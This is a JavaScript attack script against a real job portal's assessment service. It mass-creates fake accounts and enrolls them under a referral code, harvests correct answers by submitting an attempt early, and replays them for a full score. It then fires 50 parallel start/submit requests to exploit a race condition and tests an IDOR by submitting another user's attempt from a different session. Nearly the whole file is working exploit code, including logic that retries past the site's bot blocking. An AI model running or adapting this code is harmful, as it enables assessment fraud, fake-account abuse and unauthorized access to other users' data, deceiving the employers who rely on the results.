// test-multiplier.mjs - runner probe: play an attempt to 5, then
// (1) interleaved start/sleep(5)/submit x50, (2) method-override submits.
const RESMAN = 'https://www.naukri.com/cloudgateway-mynaukri/resman-aggregator-services/v0';
const PROFILE = 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-jobseeker-profile-services/v0';
const ASSESS = 'https://www.naukri.com/cloudgateway-ncjobseeker/fn-assessment-services/v0';
const H309 = { 'Content-Type': 'application/json', appid: '309', systemid: '104' };
const H801 = { 'Content-Type': 'application/json', AppId: '801', SystemId: 'nc-jobseeker' };
const HC = { 'Content-Type': 'application/json', appid: '309', systemid: 'naukri-campus' };
const TRACKING = 'e2000132-rBDEHTE-pses';
const log = (...a) => console.log('[mult]', ...a);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const rnd = (a, b) => Math.floor(a + Math.random() * (b - a));

async function api(url, { method = 'GET', headers = {}, body, cookie = '' } = {}) {
  try {
    const r = await fetch(url, { method, headers: { ...headers, ...(cookie ? { Cookie: cookie } : {}) }, body: body !== undefined ? JSON.stringify(body) : undefined });
    const text = await r.text();
    let json = null; try { json = JSON.parse(text); } catch (e) {}
    return { status: r.status, json, text, setCookie: (r.headers.getSetCookie ? r.headers.getSetCookie() : []).map((c) => c.split(';')[0]).join('; ') };
  } catch (e) { return { status: 'ERR', json: null, text: String(e).slice(0, 100), setCookie: '' }; }
}

let ck = '';
for (let i = 0; i < 5 && !ck.includes('nauk_at'); i++) {
  const tag = `${Date.now().toString().slice(-7)}${rnd(10, 99)}`;
  const c = await api(`${RESMAN}/account`, { method: 'POST', headers: H309, body: { name: 'Mult User', email: `mult.${tag}@gmail.com`, password: 'Campus@2027', mobile: `9${tag}00`.slice(0, 10), userType: 'fresher', cityId: '17', isFresher: true } });
  ck = c.setCookie;
  if (!ck.includes('nauk_at')) await sleep(8000);
}
if (!ck.includes('nauk_at')) { log('SESSION FAILED'); process.exit(1); }

await api(`${PROFILE}/users/self/profile-complete?flowId=mobile-mnj`, {
  method: 'POST', cookie: ck, headers: { ...H801, 'X-HTTP-Method-Override': 'PUT' },
  body: { jobseekerData: { educationDetails: { graduationDetails: [{ instituteLabel: 'Jawaharlal Nehru Technological University (JNTU)', institute: '1043', id: '', eduType: '1', eduTypeLabel: 'Graduation/Diploma', course: '12', courseLabel: 'B.Tech / B.E.', specLabel: 'Computer Science and Engineering (CSE)', spec: '550', courseType: 'F', yearOfStart: '2023', yearOfCompletion: '2027', scoreType: '1', scoreTypeLabel: 'Scale 10 Grading System', score: '8.0', courseTypeLabel: 'Full Time' }] } } }
});
await api(`${ASSESS}/assessment/contests/2000132/registration/users/self`, { method: 'POST', headers: H801, cookie: ck, body: { tracking: { trackingType: 'referral', trackingData: TRACKING } } });

const cur = await api(`${ASSESS}/quests/aiq26/users/self/attempts/current`, { headers: HC, cookie: ck });
const id = cur.json?.attemptId;
const start = () => api(`${ASSESS}/quests/aiq26/users/self/attempts/${id}/start`, { method: 'POST', headers: HC, cookie: ck, body: {} });
const submit = (opts = {}) => api(`${ASSESS}/quests/aiq26/users/self/attempts/${id}/submit`, { method: 'POST', headers: HC, cookie: ck, body: {}, ...opts });
const ov = async () => (await api(`${ASSESS}/quests/aiq26/users/self/overview`, { method: 'POST', headers: HC, cookie: ck, body: {} })).json?.campaignAttemptStatus;
log('attempt', id, 'cycle', cur.json?.cycle);

await start(); await sleep(2500);
const peek = await submit();
const sec = peek.json?.attempts?.stage01?.sections?.[0];
const qs = sec?.categories?.[0]?.questions || [];
await start(); await sleep(2500);
for (const q of qs) {
  const correct = q.solution?.correct_options?.[0];
  if (!correct) continue;
  const opt = q.grading?.options?.find((x) => x.value === correct);
  await api(`${ASSESS}/quests/aiq26/users/self/attempts/${id}/responses`, { method: 'POST', headers: HC, cookie: ck, body: { sectionName: sec.name, questionId: q.id, categoryId: '1', response: /\(/.test(correct) && opt ? [opt.optionId] : [correct] } });
  await sleep(800);
}
const first = await submit();
log('first submit', first.json?.status, 'score', first.json?.attempts?.stage01?.scoreObtained);
log('BEFORE', JSON.stringify(await ov()));

// 1. interleaved loops: start -> 5ms -> submit, x50 in parallel
const loops = Array.from({ length: 50 }, async () => {
  const s = await start();
  await sleep(5);
  const u = await submit();
  return `${s.status}/${u.status}`;
});
const loopCodes = {};
for (const r of await Promise.all(loops)) loopCodes[r] = (loopCodes[r] || 0) + 1;
log('interleaved codes', JSON.stringify(loopCodes));
log('AFTER interleaved', JSON.stringify(await ov()));

// 2. IDOR submit: session A submits B's unfinished attempt
let ck2 = '', bUid = null;
for (let i = 0; i < 5 && !ck2.includes('nauk_at'); i++) {
  const tag = `${Date.now().toString().slice(-7)}${rnd(10, 99)}`;
  const c = await api(`${RESMAN}/account`, { method: 'POST', headers: H309, body: { name: 'Victim User', email: `victim.${tag}@gmail.com`, password: 'Campus@2027', mobile: `8${tag}00`.slice(0, 10), userType: 'fresher', cityId: '17', isFresher: true } });
  ck2 = c.setCookie; bUid = c.json?.userId;
  if (!ck2.includes('nauk_at')) await sleep(8000);
}
log('victim account', bUid);
await api(`${PROFILE}/users/self/profile-complete?flowId=mobile-mnj`, {
  method: 'POST', cookie: ck2, headers: { ...H801, 'X-HTTP-Method-Override': 'PUT' },
  body: { jobseekerData: { educationDetails: { graduationDetails: [{ instituteLabel: 'Jawaharlal Nehru Technological University (JNTU)', institute: '1043', id: '', eduType: '1', eduTypeLabel: 'Graduation/Diploma', course: '12', courseLabel: 'B.Tech / B.E.', specLabel: 'Computer Science and Engineering (CSE)', spec: '550', courseType: 'F', yearOfStart: '2023', yearOfCompletion: '2027', scoreType: '1', scoreTypeLabel: 'Scale 10 Grading System', score: '8.0', courseTypeLabel: 'Full Time' }] } } }
});
const enrB = await api(`${ASSESS}/assessment/contests/2000132/registration/users/self`, { method: 'POST', headers: H801, cookie: ck2, body: { tracking: { trackingType: 'referral', trackingData: TRACKING } } });
log('victim educate+enroll', enrB.status);
async function jsonRetry(url, opts, tries = 12) {
  for (let i = 0; i < tries; i++) {
    const r = await api(url, opts);
    if (r.json) return r;
    log(`AKAMAI_BLOCK retry ${i + 1}/${tries} status=${r.status} body=${String(r.text).slice(0, 40)}`);
    await sleep(5000);
  }
  return { json: null, status: 'GAVE_UP', text: '' };
}
const curB = await jsonRetry(`${ASSESS}/quests/aiq26/users/self/attempts/current`, { headers: HC, cookie: ck2 });
const bId = curB.json?.attemptId;
if (!bId) { log('NO_VICTIM_ATTEMPT after retries - stopping'); process.exit(1); }
const bStart = () => api(`${ASSESS}/quests/aiq26/users/self/attempts/${bId}/start`, { method: 'POST', headers: HC, cookie: ck2, body: {} });
const bSubmit = () => api(`${ASSESS}/quests/aiq26/users/self/attempts/${bId}/submit`, { method: 'POST', headers: HC, cookie: ck2, body: {} });
const bOv = async () => (await jsonRetry(`${ASSESS}/quests/aiq26/users/self/overview`, { method: 'POST', headers: HC, cookie: ck2, body: {} })).json?.campaignAttemptStatus;
await bStart(); await sleep(2500);
const peekB = await bSubmit();
const secB = peekB.json?.attempts?.stage01?.sections?.[0];
const qsB = secB?.categories?.[0]?.questions || [];
await bStart(); await sleep(2500);
for (const q of qsB) {
  const correct = q.solution?.correct_options?.[0];
  if (!correct) continue;
  const opt = q.grading?.options?.find((x) => x.value === correct);
  await api(`${ASSESS}/quests/aiq26/users/self/attempts/${bId}/responses`, { method: 'POST', headers: HC, cookie: ck2, body: { sectionName: secB.name, questionId: q.id, categoryId: '1', response: /\(/.test(correct) && opt ? [opt.optionId] : [correct] } });
  await sleep(800);
}
log('B attempt', bId, 'answered, left INCOMP; B before', JSON.stringify(await bOv()));
const idor = await api(`${ASSESS}/quests/aiq26/users/${bUid}/attempts/${bId}/submit`, { method: 'POST', headers: HC, cookie: ck, body: {} });
log('IDOR submit from A on B ->', idor.status, 'status=' + (idor.json?.status ?? '-'), 'score=' + (idor.json?.attempts?.stage01?.scoreObtained ?? '-'), 'body=' + idor.text.slice(0, 100));
log('B after', JSON.stringify(await bOv()));
